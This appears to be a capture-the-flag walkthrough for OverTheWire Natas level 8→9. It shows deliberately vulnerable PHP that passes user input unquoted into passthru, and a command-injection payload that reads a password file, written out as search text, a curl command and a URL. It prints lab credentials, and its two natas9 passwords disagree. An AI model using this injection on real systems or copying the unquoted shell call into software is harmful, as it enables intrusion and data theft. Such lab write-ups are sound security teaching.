---
title: "OverTheWire Natas — Level 8 → 9"
description: "A step by step tutorial for OverTheWire Natas Level 8 → 9."
pubDate: "2024-02-16"
slug: "overTheWire-Natas-Level-8-to-9"
category: "Web"
series: "natas"
seriesOrder: 9
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "command-injection"]
officialUrl: "https://overthewire.org/wargames/natas/natas9.html"
comments: true
readingTime: 1
---

## Login

URL: [http://natas9.natas.labs.overthewire.org](http://natas9.natas.labs.overthewire.org)  
Credentials: **natas9:ZE1ck82lmdGIoErlhQgWND6j2Wzz6b6t**

```bash
# Using curl (optional):
curl -u natas9:ZE1ck82lmdGIoErlhQgWND6j2Wzz6b6t http://natas9.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-8-to-9/homepage.jpg)

## Task

The page provides a **search** box. Viewing the source shows the backend command it runs.

## A little bit of Theory

From the source (`index-source.html`), simplified PHP:

```php
<?php
$key = "";
if (array_key_exists("needle", $_REQUEST)) {
  $key = $_REQUEST["needle"];
}
if ($key != "") {
  passthru("grep -i $key dictionary.txt");
}
```

* `passthru()` executes a **shell command**.
* User input is concatenated straight into the command without quoting.
* That enables **command injection**: we can terminate the `grep` and run our own command using `;`.

**Further reading:**

* <a href="https://www.php.net/manual/en/function.passthru.php" target="_blank" rel="noopener">PHP: `passthru`</a>
* <a href="https://owasp.org/www-community/attacks/Command_Injection" target="_blank" rel="noopener">OWASP: Command Injection</a>

## Solution

1. **Open the source** and confirm the `passthru("grep -i $key dictionary.txt");` line.

   ![source](/assets/images/natas/level-8-to-9/code.jpg)

2. **Inject a second command** to read the next level’s password file.

   Payload for the search box:

   ```
   ; cat /etc/natas_webpass/natas10
   ```

   If you prefer `curl`, remember to URL-encode or use `--data-urlencode`:

   ```bash
   curl -u natas9:W0mMhUcRRnG8dcghE4qvk3JA9lGt8nDl \
     --data-urlencode 'needle=; cat /etc/natas_webpass/natas10' \
     http://natas9.natas.labs.overthewire.org/
   ```

3. **Read the output**: the page prints the file contents under the search results.

   ![success](/assets/images/natas/level-8-to-9/success.jpg)

## Password

```
t7I5VHvpa14sJTUGV0cbEsbYfFP2dmOu
```

**Troubleshooting**

* Your browser ate the semicolon? → Use `--data-urlencode` with curl or type `%3B` instead of `;` in the URL.
* Only seeing grep errors? → Ensure there’s a leading `;` (it terminates the `grep` command).
* Still stuck? → Try this full URL form:
  `http://natas9.natas.labs.overthewire.org/?needle=%3B%20cat%20/etc/natas_webpass/natas10`

---

**Boom 🎉** You just exploited a classic command injection to steal the next level’s password. On to **natas10**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
